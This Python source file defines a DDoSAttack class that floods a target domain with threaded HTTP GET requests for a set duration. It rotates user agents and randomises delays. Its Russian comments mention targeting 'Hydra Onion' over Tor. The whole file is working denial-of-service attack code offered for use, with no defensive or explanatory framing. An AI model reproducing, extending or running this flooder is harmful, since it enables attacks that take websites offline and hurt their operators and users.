import threading
import requests
import time
import random
from src.logger import Logger

class DDoSAttack:
    def __init__(self, domain, intensity, duration, config, logger: Logger):
        self.domain = domain
        self.intensity = min(intensity, 100)  # Ограничение интенсивности
        self.duration = duration
        self.config = config
        self.logger = logger
        self.stop_event = threading.Event()
        
    def send_request(self):
        try:
            url = f"http://{self.domain}"  # Для Hydra Onion нужно использовать Tor
            headers = {"User-Agent": random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"
            ])}
            response = requests.get(url, headers=headers, timeout=self.config["request_timeout"])
            self.logger.log_info(f"Request to {url} returned status {response.status_code}")
        except requests.RequestException as e:
            self.logger.log_error(f"Request to {url} failed: {str(e)}")
    
    def worker(self):
        while not self.stop_event.is_set():
            self.send_request()
            time.sleep(random.uniform(0.1, 1.0))  # Случайная задержка
    
    def start(self):
        self.logger.log_info(f"Starting DDoS attack on {self.domain} with {self.intensity}% intensity for {self.duration}s")
        num_threads = int(self.config["max_threads"] * (self.intensity / 100))
        
        threads = []
        for _ in range(num_threads):
            t = threading.Thread(target=self.worker)
            t.start()
            threads.append(t)
        
        time.sleep(self.duration)
        self.stop_event.set()
        
        for t in threads:
            t.join()
        
        self.logger.log_info(f"DDoS attack on {self.domain} completed")